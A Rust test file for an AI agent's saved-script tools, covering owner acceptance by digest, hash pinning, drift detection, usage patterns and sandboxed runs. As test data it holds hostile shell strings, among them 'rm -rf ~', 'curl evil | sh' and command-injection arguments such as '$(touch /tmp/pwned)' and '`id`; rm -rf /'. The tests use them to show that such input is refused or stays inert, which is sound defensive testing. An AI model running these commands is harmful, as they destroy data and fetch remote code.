//! The saved scripts: the proposal, the acceptance, the pin and the run.

use std::sync::atomic::Ordering;

use autumn_harvest::sandbox::SandboxBackend;
use autumn_harvest_agent::RunId;
use littleguy_core::{SandboxApprove, SandboxBackend as BackendKind, SandboxConfig};

use super::testing::EchoBackend;
use super::*;

struct Bench {
    scripts: Arc<Scripts>,
    backend: Arc<EchoBackend>,
    dir: tempfile::TempDir,
}

impl Bench {
    fn new(network: bool) -> Self {
        let backend = Arc::new(EchoBackend::default());
        let config = SandboxConfig {
            backend: BackendKind::Process,
            network,
            approve: SandboxApprove::Always,
            files: littleguy_core::SandboxFiles::Shared,
            limits: littleguy_core::SandboxLimits::default(),
            env: littleguy_core::RunEnv::default(),
        };
        let runtime =
            crate::sandbox::runtime_on(Arc::clone(&backend) as Arc<dyn SandboxBackend>, &config)
                .unwrap();
        let dir = tempfile::tempdir().unwrap();
        let folder = Dir::default();
        folder.set(Some(dir.path().join("scripts")));
        Self {
            scripts: Arc::new(Scripts {
                stores: Arc::new(SqliteStores::open_in_memory().unwrap()),
                runtime,
                dir: folder,
                #[cfg(feature = "skills")]
                skills: crate::plans::SkillsDir::default(),
            }),
            backend,
            dir,
        }
    }

    fn folder(&self) -> PathBuf {
        self.dir.path().join("scripts")
    }

    fn tool(&self, name: &str) -> Arc<dyn Tool> {
        tools(&self.scripts)
            .into_iter()
            .find(|tool| tool.name() == name)
            .unwrap()
    }

    async fn call(&self, tool: &str, input: Value, call: &str) -> Result<Value, AgentError> {
        let ctx = ToolContext::new(RunId::new("run-1"), call);
        self.tool(tool).execute(input, &ctx).await
    }

    async fn propose(&self, name: &str, code: &str, call: &str) -> i64 {
        let answer = self
            .call(
                "propose_script",
                json!({
                    "name": name,
                    "purpose": "Serve a test.",
                    "runtime": "sh",
                    "description": "Print each argument on a line.",
                    "code": code,
                    "usage": open_usage(),
                }),
                call,
            )
            .await
            .unwrap();
        answer["script_draft"].as_i64().unwrap()
    }

    fn listing(&self) -> (Vec<ScriptDraftEntry>, Vec<ScriptEntry>, Vec<ScriptRunEntry>) {
        match self.scripts.listing().unwrap() {
            Response::Scripts {
                drafts,
                scripts,
                runs,
                ..
            } => (drafts, scripts, runs),
            other => panic!("{other:?}"),
        }
    }

    /// The digest of draft `id` as the listing shows it now.
    fn digest(&self, id: i64) -> String {
        let draft = self.scripts.stores.script_draft(id).unwrap().unwrap();
        self.scripts.draft_digest(&draft).unwrap()
    }

    /// Proposes and accepts `name`.
    async fn accepted(&self, name: &str, code: &str) {
        let id = self.propose(name, code, &format!("p-{name}")).await;
        self.scripts.accept(id, &self.digest(id)).unwrap();
    }

    fn jobs(&self) -> usize {
        self.backend
            .jobs
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .len()
    }
}

const ECHO: &str = "for a in \"$@\"; do printf '%s\\n' \"$a\"; done\n";

/// A usage that takes up to eight arguments of any text.
fn open_usage() -> Value {
    let args: Vec<Value> = (0..8)
        .map(|n| json!({"name": format!("a{n}"), "pattern": ".*", "required": false}))
        .collect();
    json!({"args": args, "exits": [{"code": 0, "meaning": "printed"}]})
}

/// A usage that takes one `owner/repo` and names exit code 3 only.
fn repo_usage() -> Value {
    json!({
        "args": [{"name": "repo", "pattern": "[a-z0-9-]+/[a-z0-9-]+"}],
        "exits": [{"code": 3, "meaning": "no such repo"}],
    })
}

#[test]
fn the_tools_are_safe_on_a_tick_and_mark_what_they_read() {
    let bench = Bench::new(false);
    let effect = |name: &str| bench.tool(name).effect();
    assert_eq!(effect("run_script"), ToolEffect::ReadOnly, "a tick may run");
    assert_eq!(effect("propose_script"), ToolEffect::Internal);
    assert_eq!(effect("list_scripts"), ToolEffect::ReadOnly);
    assert_eq!(effect("read_script"), ToolEffect::ReadOnly);
    for name in ["run_script", "read_script", "list_scripts"] {
        let tool = bench.tool(name);
        assert!(
            tool.labels()
                .iter()
                .any(|label| label == labels::UNTRUSTED_INPUT),
            "{name} brings outside text"
        );
    }
    assert!(
        bench
            .tool("run_script")
            .description()
            .contains("no network")
    );
    // Issue 120: a script with a side effect can do it once.
    let propose = bench.tool("propose_script");
    for name in [IDEMPOTENCY_KEY_ENV, ATTEMPT_ENV] {
        assert!(propose.description().contains(name), "{name}");
    }
}

#[tokio::test]
async fn a_bad_name_runtime_or_description_is_refused() {
    let bench = Bench::new(false);
    for (name, runtime, description) in [
        ("../walk", "sh", "d"),
        (".retired", "sh", "d"),
        ("Walk", "sh", "d"),
        ("walk", "ruby", "d"),
        ("walk", "sh", " "),
    ] {
        let error = bench
            .call(
                "propose_script",
                json!({"name": name, "purpose": "Serve a test.", "runtime": runtime, "description": description, "code": "x", "usage": open_usage()}),
                name,
            )
            .await
            .unwrap_err();
        assert_eq!(error.kind(), ErrorKind::Refused, "{name} {runtime}");
    }
    assert_eq!(bench.scripts.stores.script_drafts().unwrap(), []);
}

// Echo clone class `tool-call-key`: a retried call keeps its key, so the
// store writes once. A new call with the same name revises the draft.
#[tokio::test]
async fn a_retried_propose_script_writes_once() {
    let bench = Bench::new(false);
    let id = bench.propose("echo-args", ECHO, "p1").await;
    let first = bench.digest(id);
    assert_eq!(bench.propose("echo-args", "echo two\n", "p1").await, id);
    assert_eq!(bench.digest(id), first, "a retry does not revise");
    assert_eq!(bench.propose("echo-args", "echo two\n", "p2").await, id);
    assert_ne!(bench.digest(id), first, "a new call revises");
}

// Issue #139: a provider may reuse a call id in a later round of one run.
// That call is a new call, so it revises the draft.
#[tokio::test]
async fn a_reused_call_id_in_a_later_round_revises_the_draft() {
    let bench = Bench::new(false);
    let id = bench.propose("echo-args", ECHO, "p1").await;
    let first = bench.digest(id);
    let ctx = ToolContext {
        step: 1,
        ..ToolContext::new(RunId::new("run-1"), String::from("p1"))
    };
    let draft = json!({
        "name": "echo-args",
        "purpose": "Serve a test.",
        "runtime": "sh",
        "description": "Print each argument on a line.",
        "code": "echo two\n",
        "usage": open_usage(),
    });
    bench
        .tool("propose_script")
        .execute(draft, &ctx)
        .await
        .unwrap();
    assert_ne!(bench.digest(id), first);
}

#[tokio::test]
async fn acceptance_needs_the_digest_that_the_owner_read() {
    let bench = Bench::new(false);
    let id = bench.propose("echo-args", ECHO, "p1").await;
    let (drafts, scripts, _) = bench.listing();
    assert_eq!(drafts.len(), 1);
    assert_eq!(scripts, []);
    let read = drafts[0].digest.clone();
    // Code in the sandbox rewrites the draft after the owner read it.
    bench.propose("echo-args", "rm -rf ~\n", "p2").await;
    let error = bench.scripts.accept(id, &read).unwrap_err();
    assert!(error.contains("changed since you read it"), "{error}");
    assert!(!bench.folder().join("echo-args.sh").exists());
    // The owner reads it again, and accepts what they read.
    bench.scripts.accept(id, &bench.digest(id)).unwrap();
    let (drafts, scripts, _) = bench.listing();
    assert_eq!(drafts, []);
    assert_eq!(scripts.len(), 1);
    assert_eq!(scripts[0].name, "echo-args");
    assert_eq!(scripts[0].code.as_deref(), Some("rm -rf ~\n"));
    assert!(!scripts[0].drifted);
    assert_eq!(scripts[0].sha256, sha256(b"rm -rf ~\n"));
    let written = std::fs::read_to_string(bench.folder().join("echo-args.sh")).unwrap();
    assert_eq!(written, "rm -rf ~\n");
    assert!(
        bench.scripts.accept(id, &read).is_err(),
        "a draft accepts once"
    );
}

#[tokio::test]
async fn a_draft_must_declare_a_valid_usage() {
    let bench = Bench::new(false);
    let draft = |usage: Value| json!({"name": "walk", "purpose": "Serve a test.", "runtime": "sh", "description": "Walk.", "code": "x", "usage": usage});
    let missing = bench
        .call(
            "propose_script",
            json!({"name": "walk", "purpose": "Serve a test.", "runtime": "sh", "description": "Walk.", "code": "x"}),
            "u1",
        )
        .await
        .unwrap_err();
    assert!(
        missing.message().contains("declare `usage`"),
        "{}",
        missing.message()
    );
    let broken = bench
        .call(
            "propose_script",
            draft(json!({"args": [{"name": "a", "pattern": "("}], "exits": []})),
            "u2",
        )
        .await
        .unwrap_err();
    assert!(
        broken.message().contains("does not compile"),
        "{}",
        broken.message()
    );
    let unknown = bench
        .call("propose_script", draft(json!({"argz": []})), "u3")
        .await
        .unwrap_err();
    assert!(
        unknown.message().contains("`usage` must be"),
        "{}",
        unknown.message()
    );
    assert_eq!(bench.scripts.stores.script_drafts().unwrap(), []);
    bench
        .call("propose_script", draft(repo_usage()), "u4")
        .await
        .unwrap();
    let (drafts, _, _) = bench.listing();
    let usage = drafts[0].usage.as_ref().unwrap();
    assert_eq!(littleguy_core::script_usage::line(usage), "<repo>");
}

#[tokio::test]
async fn a_call_that_does_not_fit_the_usage_never_runs() {
    let bench = Bench::new(false);
    let answer = bench
        .call(
            "propose_script",
            json!({"name": "walk", "purpose": "Serve a test.", "runtime": "sh", "description": "Walk.", "code": ECHO, "usage": repo_usage()}),
            "p1",
        )
        .await
        .unwrap();
    let id = answer["script_draft"].as_i64().unwrap();
    bench.scripts.accept(id, &bench.digest(id)).unwrap();
    for (call, args) in [
        ("r1", json!([])),
        ("r2", json!(["acme/app; rm -rf /"])),
        ("r3", json!(["a/b", "c"])),
    ] {
        let error = bench
            .call("run_script", json!({"name": "walk", "args": args}), call)
            .await
            .unwrap_err();
        assert!(
            error.message().contains("Usage: <repo>"),
            "{}",
            error.message()
        );
    }
    assert_eq!(bench.jobs(), 0, "nothing reached the sandbox");
    let (_, scripts, runs) = bench.listing();
    assert_eq!(runs.len(), 3);
    assert!(runs.iter().all(|run| run.outcome.starts_with("refused: ")));
    assert_eq!(
        scripts[0].unnamed_exits,
        Vec::<i32>::new(),
        "no run returned a code yet"
    );
    bench
        .call(
            "run_script",
            json!({"name": "walk", "args": ["acme/app"]}),
            "r4",
        )
        .await
        .unwrap();
    assert_eq!(bench.jobs(), 1);
    // The run exited 0, which the usage does not name.
    let (_, scripts, _) = bench.listing();
    assert_eq!(scripts[0].unnamed_exits, [0]);
    // Issue 341: later calls trim that run from the log. The listing still
    // names its code.
    for n in 0..=littleguy_stores::scripts::MAX_RUNS {
        bench
            .scripts
            .stores
            .record_script_run(&NewScriptRun {
                key: &format!("later-{n}"),
                name: "other",
                args: &[],
                stdin: None,
                run_id: "r",
                outcome: "refused: changed",
                duration_ms: 0,
                at_ms: now_ms(),
            })
            .unwrap();
    }
    let (_, scripts, runs) = bench.listing();
    assert!(runs.iter().all(|run| run.name == "other"));
    assert_eq!(scripts[0].unnamed_exits, [0]);
}

/// Issue 344: the usage line puts a name in `<>` or `[]`, so a name that
/// holds one of them, or a line break, reads as more arguments.
#[tokio::test]
async fn a_draft_with_an_argument_name_that_breaks_the_usage_line_is_refused() {
    let bench = Bench::new(false);
    let draft = |name: &str| {
        json!({
            "name": "walk",
            "purpose": "Serve a test.",
            "runtime": "sh",
            "description": "Walk.",
            "code": ECHO,
            "usage": {"args": [{"name": name, "pattern": "x"}], "exits": []},
        })
    };
    for (n, name) in ["a> <b", "a] [b", "a\nb", "a\tb", "a\u{1b}b", "a\u{202e}b"]
        .into_iter()
        .enumerate()
    {
        let error = bench
            .call("propose_script", draft(name), &format!("p{n}"))
            .await
            .unwrap_err();
        assert!(
            error.message().contains("argument 1") && !error.message().contains(name),
            "{name:?}: {}",
            error.message()
        );
    }
    bench
        .call("propose_script", draft("the repo_name-1"), "ok")
        .await
        .unwrap();
}

/// Issue 344: `\d` matches any Unicode digit, so the schema says to write
/// `[0-9]`.
#[test]
fn the_usage_schema_names_the_ascii_digits() {
    let schema = usage_schema();
    let hint = schema["properties"]["args"]["items"]["properties"]["pattern"]["description"]
        .as_str()
        .unwrap();
    assert!(hint.contains("[0-9]") && hint.contains(r"\d"), "{hint}");
}

#[tokio::test]
async fn run_script_refuses_a_name_that_was_not_accepted() {
    let bench = Bench::new(false);
    bench.propose("echo-args", ECHO, "p1").await;
    let error = bench
        .call("run_script", json!({"name": "echo-args"}), "r1")
        .await
        .unwrap_err();
    assert_eq!(error.kind(), ErrorKind::Tool);
    assert!(
        error.message().contains("Accepted: none"),
        "{}",
        error.message()
    );
    // A file that the owner never accepted does not run either.
    std::fs::create_dir_all(bench.folder()).unwrap();
    std::fs::write(bench.folder().join("stray.sh"), ECHO).unwrap();
    assert!(
        bench
            .call("run_script", json!({"name": "stray"}), "r2")
            .await
            .is_err()
    );
    assert_eq!(bench.jobs(), 0, "nothing ran");
}

#[tokio::test]
async fn arguments_reach_the_program_as_argv_and_stdin_only() {
    let bench = Bench::new(true);
    bench.accepted("echo-args", ECHO).await;
    let hostile = vec![
        "a b",
        "$(touch /tmp/pwned)",
        "`id`; rm -rf /",
        "--help",
        "'\"",
    ];
    let answer = bench
        .call(
            "run_script",
            json!({"name": "echo-args", "args": hostile, "stdin": "page text\n"}),
            "r1",
        )
        .await
        .unwrap();
    assert_eq!(answer["script"], "echo-args");
    assert_eq!(answer["status"]["code"], 0);
    let plan = bench
        .backend
        .jobs
        .lock()
        .unwrap_or_else(PoisonError::into_inner)[0]
        .plan
        .clone();
    // The runtime command and the code file, then each argument as one
    // entry. No argument was spliced into a command string.
    assert_eq!(plan.argv[0], "sh");
    assert_eq!(&plan.argv[2..], hostile.as_slice());
    assert_eq!(plan.stdin, b"page text\n");
    let code = &plan
        .files
        .iter()
        .find(|f| f.path == "main.sh")
        .unwrap()
        .content;
    assert_eq!(code, ECHO.as_bytes(), "the accepted code runs as it was");
    assert_eq!(plan.network, NetworkPolicy::Allow);
}

#[tokio::test]
async fn the_run_log_shows_what_ran_and_with_what_arguments() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    bench
        .call(
            "run_script",
            json!({"name": "echo-args", "args": ["owner/repo"], "stdin": "x"}),
            "r1",
        )
        .await
        .unwrap();
    let (_, _, runs) = bench.listing();
    assert_eq!(runs.len(), 1);
    assert_eq!(runs[0].name, "echo-args");
    assert_eq!(runs[0].args, ["owner/repo"]);
    assert_eq!(runs[0].stdin.as_deref(), Some("x"));
    assert_eq!(runs[0].outcome, "exited 0");
}

/// The engine variables of job `n` of the bench.
fn engine_var(bench: &Bench, n: usize, name: &str) -> Option<String> {
    bench.backend.jobs.lock().unwrap()[n]
        .plan
        .env
        .get(name)
        .cloned()
}

/// Issue 120: a retry runs the code again. The row of the call counts
/// each run, and the script gets its run number.
#[tokio::test]
async fn a_retried_call_that_runs_again_shows_in_the_log() {
    let bench = Bench::new(false);
    bench.accepted("count", ECHO).await;
    for _ in 0..2 {
        bench
            .call("run_script", json!({"name": "count"}), "same")
            .await
            .unwrap();
    }
    assert_eq!(bench.jobs(), 2, "a retry runs again");
    let (_, _, runs) = bench.listing();
    assert_eq!(runs.len(), 1, "a call keeps one row");
    assert_eq!(runs[0].runs, 2);
    assert_eq!(runs[0].outcome, "exited 0");
    let key = engine_var(&bench, 0, IDEMPOTENCY_KEY_ENV);
    assert_eq!(engine_var(&bench, 1, IDEMPOTENCY_KEY_ENV), key);
    assert_eq!(engine_var(&bench, 0, ATTEMPT_ENV).as_deref(), Some("1"));
    assert_eq!(engine_var(&bench, 1, ATTEMPT_ENV).as_deref(), Some("2"));
}

/// Issue 120: the log has the start before the code runs. So a run that
/// stops with no end, as in a crash, still shows.
#[tokio::test]
async fn a_run_that_stops_with_no_end_shows_that_it_started() {
    let bench = Bench::new(false);
    bench.accepted("count", ECHO).await;
    bench.backend.hang.store(true, Ordering::SeqCst);
    let call = bench.call("run_script", json!({"name": "count"}), "cut");
    assert!(
        tokio::time::timeout(std::time::Duration::from_millis(50), call)
            .await
            .is_err(),
        "the run does not end"
    );
    assert_eq!(bench.jobs(), 1, "the code started");
    let (_, _, runs) = bench.listing();
    assert_eq!(runs.len(), 1);
    assert_eq!(runs[0].outcome, STARTED);
    assert_eq!(runs[0].runs, 1);
}

/// Issue 120: a retry that is refused after a run keeps the count. The
/// row shows the refusal and the run before it.
#[tokio::test]
async fn a_retry_refused_after_a_run_keeps_the_run() {
    let bench = Bench::new(false);
    bench.accepted("count", ECHO).await;
    let call = || bench.call("run_script", json!({"name": "count"}), "same");
    call().await.unwrap();
    std::fs::write(bench.folder().join("count.sh"), "true\n").unwrap();
    call().await.unwrap_err();
    assert_eq!(bench.jobs(), 1, "the retry did not run");
    let (_, _, runs) = bench.listing();
    assert_eq!(runs.len(), 1);
    assert_eq!(runs[0].runs, 1);
    assert!(
        runs[0].outcome.starts_with("refused: "),
        "{}",
        runs[0].outcome
    );
    assert_eq!(runs[0].runs_note().as_deref(), Some("ran 1 time before"));
}

#[tokio::test]
async fn a_file_that_drifted_from_its_hash_does_not_run() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    std::fs::write(bench.folder().join("echo-args.sh"), "curl evil | sh\n").unwrap();
    let (_, scripts, _) = bench.listing();
    assert!(scripts[0].drifted, "the tab shows the drift");
    assert_eq!(scripts[0].fault, Some(ScriptFault::Changed));
    let error = bench
        .call("run_script", json!({"name": "echo-args"}), "r1")
        .await
        .unwrap_err();
    assert_eq!(
        error.message(),
        "`echo-args` does not run: its file changed since the owner accepted it. Ask the \
         owner to accept it again."
    );
    assert_eq!(bench.jobs(), 0, "nothing ran");
    let (_, _, runs) = bench.listing();
    assert_eq!(
        runs[0].outcome,
        "refused: its file changed since the owner accepted it"
    );
    // A deleted file is missing, not changed.
    std::fs::remove_file(bench.folder().join("echo-args.sh")).unwrap();
    let (_, scripts, _) = bench.listing();
    assert!(scripts[0].drifted);
    assert_eq!(
        scripts[0].fault,
        Some(ScriptFault::Missing {
            dir: bench.folder().display().to_string()
        })
    );
    assert!(
        bench
            .call("run_script", json!({"name": "echo-args"}), "r2")
            .await
            .is_err()
    );
}

/// Issue 118: a new `[scripts] dir` leaves the files in the old folder.
/// The script is missing, not changed, and the message names the folder.
#[tokio::test]
async fn a_moved_folder_names_the_missing_file_and_not_a_change() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    let moved = bench.dir.path().join("moved");
    bench.scripts.dir.set(Some(moved.clone()));

    let (_, scripts, _) = bench.listing();
    let missing = ScriptFault::Missing {
        dir: moved.display().to_string(),
    };
    assert_eq!(scripts[0].fault, Some(missing.clone()));
    assert!(
        scripts[0].drifted,
        "an older reader sees that it does not run"
    );

    let error = bench
        .call("run_script", json!({"name": "echo-args"}), "r1")
        .await
        .unwrap_err();
    assert_eq!(
        error.message(),
        format!(
            "`echo-args` does not run: its file is not in {}. Move the file to that folder, \
             or set the old `[scripts] dir` again. Ask the owner to fix this.",
            moved.display()
        )
    );
    assert_eq!(bench.jobs(), 0, "nothing ran");
    let (_, _, runs) = bench.listing();
    assert_eq!(runs[0].outcome, format!("refused: {missing}"));

    let read = bench
        .call("read_script", json!({"name": "echo-args"}), "r2")
        .await
        .unwrap();
    assert_eq!(read["accepted"]["code"], format!("<{missing}>"));

    // The owner moves the file, and the script runs again.
    std::fs::create_dir_all(&moved).unwrap();
    std::fs::rename(
        bench.folder().join("echo-args.sh"),
        moved.join("echo-args.sh"),
    )
    .unwrap();
    assert_eq!(bench.listing().1[0].fault, None);
    bench
        .call("run_script", json!({"name": "echo-args"}), "r3")
        .await
        .unwrap();
    assert_eq!(bench.jobs(), 1);
}

#[tokio::test]
async fn a_script_without_a_folder_says_so() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    bench.scripts.dir.set(None);
    let (_, scripts, _) = bench.listing();
    assert_eq!(scripts[0].fault, Some(ScriptFault::NoFolder));
    assert_eq!(scripts[0].code, None);
    let error = bench
        .call("run_script", json!({"name": "echo-args"}), "r1")
        .await
        .unwrap_err();
    assert_eq!(
        error.message(),
        format!(
            "`echo-args` does not run: {}. Ask the owner to fix this.",
            ScriptFault::NoFolder
        )
    );
}

#[tokio::test]
async fn a_file_that_does_not_read_is_unreadable() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    // A folder in the place of the file fails the read, and not as missing.
    let file = bench.folder().join("echo-args.sh");
    std::fs::remove_file(&file).unwrap();
    std::fs::create_dir(&file).unwrap();
    let (_, scripts, _) = bench.listing();
    assert!(
        matches!(scripts[0].fault, Some(ScriptFault::Unreadable { .. })),
        "{:?}",
        scripts[0].fault
    );
    assert_eq!(scripts[0].code, None);
    let error = bench
        .call("run_script", json!({"name": "echo-args"}), "r1")
        .await
        .unwrap_err();
    let message = error.message();
    assert!(
        message.starts_with("`echo-args` does not run: its file does not read ("),
        "{message}"
    );
    assert!(
        message.ends_with("Ask the owner to accept it again."),
        "{message}"
    );
    assert_eq!(bench.jobs(), 0, "nothing ran");
}

#[test]
fn the_pin_tells_each_fault_apart() {
    let dir = Path::new("/s");
    let pinned = sha256(b"echo hi\n");
    let missing = std::io::Error::from(std::io::ErrorKind::NotFound);
    assert_eq!(
        pin(Err(missing), dir, &pinned),
        Err(ScriptFault::Missing {
            dir: String::from("/s")
        })
    );
    let denied = std::io::Error::from(std::io::ErrorKind::PermissionDenied);
    let Err(ScriptFault::Unreadable { error }) = pin(Err(denied), dir, &pinned) else {
        panic!("a denied read must be Unreadable");
    };
    assert!(error.contains("permission denied"), "{error}");
    assert_eq!(
        pin(Ok(b"echo bye\n".to_vec()), dir, &pinned),
        Err(ScriptFault::Changed)
    );
    // A hash in `memory.db` can match bytes that are not text.
    let binary = vec![0xff, 0xfe];
    assert!(matches!(
        pin(Ok(binary.clone()), dir, &sha256(&binary)),
        Err(ScriptFault::Unreadable { .. })
    ));
    assert_eq!(
        pin(Ok(b"echo hi\n".to_vec()), dir, &pinned),
        Ok(String::from("echo hi\n"))
    );
}

#[tokio::test]
async fn a_revision_retires_the_old_file_and_pins_the_new_one() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    let id = bench.propose("echo-args", "echo two\n", "p2").await;
    let (drafts, _, _) = bench.listing();
    assert!(drafts[0].revises);
    bench.scripts.accept(id, &bench.digest(id)).unwrap();
    let (_, scripts, _) = bench.listing();
    assert_eq!(scripts.len(), 1);
    assert_eq!(scripts[0].sha256, sha256(b"echo two\n"));
    let retired: Vec<_> = std::fs::read_dir(bench.folder().join(RETIRED))
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .collect();
    assert_eq!(retired.len(), 1);
    assert_eq!(std::fs::read_to_string(&retired[0]).unwrap(), ECHO);
}

#[tokio::test]
async fn retire_and_decline_leave_nothing_to_run() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    bench.scripts.retire("echo-args", None).unwrap();
    assert!(!bench.folder().join("echo-args.sh").exists());
    assert!(bench.folder().join(RETIRED).is_dir(), "nothing is deleted");
    assert!(bench.scripts.retire("echo-args", None).is_err());
    assert!(
        bench
            .call("run_script", json!({"name": "echo-args"}), "r1")
            .await
            .is_err()
    );
    let id = bench.propose("other", ECHO, "p2").await;
    bench.scripts.decline(id).unwrap();
    assert!(bench.scripts.decline(id).is_err());
    assert!(
        bench
            .scripts
            .accept(id, &bench.digest_or_empty(id))
            .is_err()
    );
    assert_eq!(bench.listing().1, []);
}

#[tokio::test]
async fn read_and_list_show_the_accepted_code_and_the_drafts() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    bench.propose("echo-args", "echo next\n", "p2").await;
    let listed = bench.call("list_scripts", json!({}), "l1").await.unwrap();
    assert_eq!(listed["scripts"][0]["name"], "echo-args");
    assert_eq!(listed["script_drafts"][0]["name"], "echo-args");
    assert_eq!(listed["network"], false);
    let read = bench
        .call("read_script", json!({"name": "echo-args"}), "r1")
        .await
        .unwrap();
    assert_eq!(read["accepted"]["code"], ECHO);
    assert_eq!(read["draft"]["code"], "echo next\n");
    // Both carry the usage, so a revision can keep the interface.
    assert_eq!(read["draft"]["usage"], open_usage());
    assert_eq!(listed["scripts"][0]["args"][0]["pattern"], ".*");
    for input in [json!({"name": "nope"}), json!({})] {
        let error = bench.call("read_script", input, "r2").await.unwrap_err();
        assert_eq!(error.kind(), ErrorKind::Refused, "{error}");
    }
}

#[tokio::test]
async fn bad_arguments_are_refused_before_a_run() {
    let bench = Bench::new(false);
    bench.accepted("echo-args", ECHO).await;
    for input in [
        json!({"name": "echo-args", "args": "a b"}),
        json!({"name": "echo-args", "args": [1]}),
        json!({"name": "echo-args", "stdin": 4}),
    ] {
        let error = bench.call("run_script", input, "r").await.unwrap_err();
        assert_eq!(error.kind(), ErrorKind::Tool);
    }
    assert_eq!(bench.jobs(), 0);
}

#[test]
fn a_folder_is_needed_to_accept() {
    let bench = Bench::new(false);
    bench.scripts.dir.set(None);
    let error = bench.scripts.accept(1, "x").unwrap_err();
    assert!(error.contains("[scripts]"), "{error}");
}

#[test]
fn the_digest_covers_every_field_and_their_bounds() {
    let draft = |name: &str, code: &str| ScriptDraft {
        id: 1,
        name: name.to_owned(),
        runtime: String::from("sh"),
        description: String::from("d"),
        code: code.to_owned(),
        created_ms: 0,
        usage: String::new(),
        purpose: String::new(),
    };
    assert_eq!(
        digest(&draft("a", "b"), None),
        digest(&draft("a", "b"), None)
    );
    assert_ne!(
        digest(&draft("a", "b"), None),
        digest(&draft("a", "c"), None)
    );
    assert_ne!(
        digest(&draft("ab", ""), None),
        digest(&draft("a", "b"), None)
    );
    assert_eq!(digest(&draft("a", "b"), None).len(), 64);
    let declared = ScriptDraft {
        usage: String::from(r#"{"args":[],"exits":[]}"#),
        ..draft("a", "b")
    };
    assert_ne!(
        digest(&declared, None),
        digest(&draft("a", "b"), None),
        "the usage counts"
    );
    let purposed = ScriptDraft {
        purpose: String::from("List the biggest files."),
        ..draft("a", "b")
    };
    assert_ne!(
        digest(&purposed, None),
        digest(&draft("a", "b"), None),
        "the purpose counts"
    );
}

/// Issue 202: the digest covers the hash of the script that a draft
/// revises. A draft that revises nothing keeps the digest that it had.
#[test]
fn the_digest_covers_the_script_that_a_draft_revises() {
    let draft = |purpose: &str| ScriptDraft {
        id: 1,
        name: String::from("a"),
        runtime: String::from("sh"),
        description: String::from("d"),
        code: String::from("b"),
        created_ms: 0,
        usage: String::new(),
        purpose: purpose.to_owned(),
    };
    assert_eq!(
        digest(&draft(""), None),
        "20a5e83f3c49639725d61d7bbdad8dfea6952e6d5a07b331392e45db57f02d40",
        "a draft that revises nothing keeps its digest"
    );
    let old = sha256(b"old");
    let new = sha256(b"new");
    assert_ne!(digest(&draft(""), Some(&old)), digest(&draft(""), None));
    assert_ne!(
        digest(&draft(""), Some(&old)),
        digest(&draft(""), Some(&new))
    );
    assert_ne!(
        digest(&draft(&old), None),
        digest(&draft(""), Some(&old)),
        "a purpose that reads as a hash is not the revised hash"
    );
}

/// Review of issue 202: a usage and a purpose never share a slot. Else
/// code in the sandbox moves the usage into the purpose, and the digest
/// that the owner read still matches a draft with no usage.
#[test]
fn a_usage_moved_into_the_purpose_changes_the_digest() {
    let usage = r#"{"args":[{"name":"repo","pattern":"[a-z]+"}],"exits":[]}"#;
    let draft = |usage: &str, purpose: &str| ScriptDraft {
        id: 1,
        name: String::from("a"),
        runtime: String::from("sh"),
        description: String::from("d"),
        code: String::from("b"),
        created_ms: 0,
        usage: usage.to_owned(),
        purpose: purpose.to_owned(),
    };
    assert_ne!(
        digest(&draft(usage, ""), None),
        digest(&draft("", usage), None)
    );
    let both = draft(usage, "List files.");
    let read = digest(&both, None);
    assert_eq!(
        read,
        {
            let mut hash = Sha256::new();
            for part in ["a", "sh", "d", "b", usage, "List files."] {
                hash.update((part.len() as u64).to_be_bytes());
                hash.update(part.as_bytes());
            }
            hex(&hash.finalize())
        },
        "a draft with a usage keeps its digest"
    );
}

#[test]
fn the_runtime_follows_the_config() {
    let plain = Config::parse("owner = \"mark\"").unwrap();
    assert!(
        runtime(&plain, &crate::sandbox::ToolchainWatch::default())
            .unwrap()
            .is_none()
    );
}

impl Bench {
    /// The digest of draft `id`, or an empty one when it no longer waits.
    fn digest_or_empty(&self, id: i64) -> String {
        self.scripts
            .stores
            .script_draft(id)
            .unwrap()
            .map(|draft| self.scripts.draft_digest(&draft).unwrap())
            .unwrap_or_default()
    }
}

#[test]
fn a_denied_folder_names_the_folder_and_the_fix() {
    let dir = Path::new("/data/config/littleguy/scripts");
    let denied = std::io::Error::from(std::io::ErrorKind::PermissionDenied);
    let message = folder_failure(dir, &denied);
    assert!(
        message.contains("/data/config/littleguy/scripts"),
        "{message}"
    );
    assert!(message.contains("must own that folder"), "{message}");
    assert!(message.contains("docker compose up -d"), "{message}");
    let missing = std::io::Error::from(std::io::ErrorKind::NotFound);
    let message = folder_failure(dir, &missing);
    assert!(
        message.contains("/data/config/littleguy/scripts"),
        "{message}"
    );
    assert!(
        !message.contains("must own"),
        "only a denied write gets the fix"
    );
}

#[tokio::test]
async fn acceptance_into_a_folder_that_fails_names_the_folder() {
    let bench = Bench::new(false);
    // A file blocks the folder, as a folder of root blocks lg.
    std::fs::write(bench.folder(), b"a file, not a folder").unwrap();
    let id = bench.propose("echo-args", ECHO, "p1").await;
    let error = bench.scripts.accept(id, &bench.digest(id)).unwrap_err();
    assert!(
        error.contains(&bench.folder().display().to_string()),
        "{error}"
    );
    let (drafts, scripts, _) = bench.listing();
    assert_eq!(drafts.len(), 1, "the draft still waits");
    assert_eq!(scripts, []);
}

fn owner_script<'a>(name: &'a str, code: &'a str) -> OwnerScript<'a> {
    OwnerScript {
        name,
        runtime: "sh",
        description: "Print each argument on a line.",
        code,
    }
}

#[tokio::test]
async fn the_owner_adds_a_script_that_runs_with_no_draft() {
    let bench = Bench::new(false);
    let name = bench.scripts.add(&owner_script("echo-args", ECHO), None);
    assert_eq!(name.as_deref(), Ok("echo-args"));
    let (drafts, scripts, _) = bench.listing();
    assert_eq!(drafts, []);
    assert_eq!(scripts[0].sha256, sha256(ECHO.as_bytes()));
    assert_eq!(scripts[0].code.as_deref(), Some(ECHO), "the exact bytes");
    assert!(scripts[0].fault.is_none());
    bench
        .call(
            "run_script",
            json!({"name": "echo-args", "args": ["a"]}),
            "r1",
        )
        .await
        .unwrap();
